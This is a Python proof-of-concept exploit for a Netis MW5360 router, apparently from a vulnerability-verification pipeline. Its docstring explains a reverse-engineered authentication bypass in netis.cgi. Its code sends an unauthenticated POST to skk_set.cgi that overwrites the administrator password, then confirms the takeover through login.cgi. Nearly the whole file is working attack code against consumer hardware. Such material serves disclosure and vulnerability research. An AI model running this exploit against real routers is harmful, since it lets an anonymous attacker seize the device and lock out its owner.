#!/usr/bin/env python3
"""VULN-mw5360-11 - Netis MW5360 V1.0.1.7563 unauthenticated admin password change.

netis.cgi dispatches on the basename of argv[0].  Every request goes through
check_login() (0x4214fc) and IGD_GetCgiHandler() (0x407900).  IGD_GetCgiHandler
walks IGD_CGI_FUN_MAP (0x43a8c0, 12-byte entries {name, handler, flags}):

    if (login_flag != 0) return handler;          /* logged in            */
    if (flags & 2)       return handler;          /* public table entry   */
    if (*(u8  *)(pMib + 0xbe) != 1) return handler;
    if (*(s8  *)(pMib + 0xe1) == 0) return handler;
    ... print [ "%d" ] and refuse

skk_set.cgi is registered with flags == 1 (not the public flags == 2), i.e. it
is meant to require a login.  In the default MIB state of the stock firmware
the generic bypass condition above still holds, so an *unauthenticated* POST
reaches skk_set -> loop_set (0x4193b4) -> table entry "passwd_set" (index 52,
handler=0 -> setTblList 0x41653c), which writes the administrator password
(apmib oid 0x15e / the same value login.cgi compares against, 0x421858).

The PoC proves the write end-to-end through the login handler itself, not by
looking at the skk_set response alone:

  1. context: no cookie is ever sent, and skk_get.cgi routerState reports
     "login_flag":"0"  (we are not logged in);
  2. baseline control: login.cgi with the password we are about to set is
     rejected (["21"]) -- it is the wrong password before the write;
  3. negative control: the same skk_set.cgi POST with the table key misspelled
     (passwdset_typo instead of passwd_set) answers ["-1"] and the password
     is unchanged (login.cgi still answers ["21"]);
  4. trigger: unauthenticated POST skk_set.cgi
       mode_name=skk_set&app=passwd&passwd_set=passwd_set
       &password=<b64(new)>&new_pwd_confirm=<b64(new)>&wl_link=0
     answers ["SUCCESS"];
  5. verify: login.cgi with the new password now answers ["SUCCESS", <sid>]
     while login.cgi without a password (the shipped empty default) now
     answers ["21"].

That is: an anonymous HTTP client changed the router administrator password.

CVSS 3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 9.8 (Critical).

Usage:
    python3 poc/vuln-mw5360-11-unauth-passwd-change.py --target http://127.0.0.1:PORT
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-11-unauth-passwd-change.py --target 127.0.0.1 --port PORT
"""
import argparse
import base64
import json
import os
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
LOGIN = "/cgi-bin/login.cgi"
STATE = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("latin1", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("latin1", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def b64(s):
    return base64.b64encode(s.encode("utf-8")).decode("ascii")


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def login(base, pw_b64=None):
    """Call login.cgi; return (raw_body, parsed_list_or_None)."""
    url = base + LOGIN
    if pw_b64 is not None:
        url += "?password=" + urllib.parse.quote(pw_b64)
    st, body = http_request(url)
    try:
        parsed = json.loads(body)
    except Exception:
        parsed = None
    return st, body, parsed


def login_ok(parsed):
    return isinstance(parsed, list) and len(parsed) >= 2 and parsed[0] == "SUCCESS"


def login_fail(parsed):
    return isinstance(parsed, list) and len(parsed) == 1 and str(parsed[0]) in ("21", "-1")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={host} port={port}")

    # unique per verification run -> baseline is always a real "wrong password"
    newpw = "AuthPw-" + (nonce() or "NoNonceFallback")
    newpw_b64 = b64(newpw)

    checks = Checks()

    # 1. context: anonymous client, login_flag == 0
    st, state = http_request(base + STATE)
    checks.add("context: anonymous client sees login_flag=0",
               st == 200 and '"login_flag":"0"' in state,
               f"HTTP {st} body[:120]={state[:120]!r}")

    # 2. baseline control: the password we are about to set is currently wrong
    st, raw, parsed = login(base, newpw_b64)
    checks.add("baseline: login with the target password is rejected",
               login_fail(parsed), f"HTTP {st} body={raw[:120]!r}")

    # 3. negative control: misspelled table key -> ["-1"], password unchanged
    bad = urllib.parse.urlencode({
        "mode_name": "skk_set", "app": "passwd",
        "passwdset_typo": "passwd_set",
        "password": newpw_b64, "new_pwd_confirm": newpw_b64, "wl_link": "0",
    }).encode()
    st, body = http_request(base + SKKSET, method="POST", data=bad,
                            headers={"Content-Type": "application/x-www-form-urlencoded"})
    st2, raw2, parsed2 = login(base, newpw_b64)
    checks.add("control: misspelled passwd_set key rejected and password unchanged",
               st == 200 and '"-1"' in body.replace(" ", "") and login_fail(parsed2),
               f"skk_set HTTP {st} body={body[:80]!r}; login HTTP {st2} body={raw2[:60]!r}")

    # 4. trigger: unauthenticated skk_set.cgi passwd_set
    payload = urllib.parse.urlencode({
        "mode_name": "skk_set", "app": "passwd", "passwd_set": "passwd_set",
        "password": newpw_b64, "new_pwd_confirm": newpw_b64, "wl_link": "0",
    }).encode()
    st, body = http_request(base + SKKSET, method="POST", data=payload,
                            headers={"Content-Type": "application/x-www-form-urlencoded"})
    checks.add("trigger: anonymous skk_set.cgi passwd_set accepted",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:120]!r}")

    # 5. verify: the new password now authenticates; the empty default no longer does
    st, raw, parsed = login(base, newpw_b64)
    sid = parsed[1] if login_ok(parsed) else ""
    checks.add("verify: login with the new password succeeds and returns a session",
               login_ok(parsed) and len(sid) >= 16,
               f"HTTP {st} body={raw[:120]!r}")
    st, raw_empty, parsed_empty = login(base, None)
    checks.add("verify: shipped empty password is no longer accepted",
               login_fail(parsed_empty), f"HTTP {st} body={raw_empty[:120]!r}")

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    finish("PASS" if ok else "FAIL",
           ("unauthenticated POST skk_set.cgi passwd_set=passwd_set changed the admin "
            "password: login.cgi rejected the new password before the write and returned "
            "[\"SUCCESS\", <31-char session>] after it; empty default now rejected; "
            "no cookie sent, login_flag=0") if ok else
           "one or more checks failed (see [FAIL] lines above)")


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
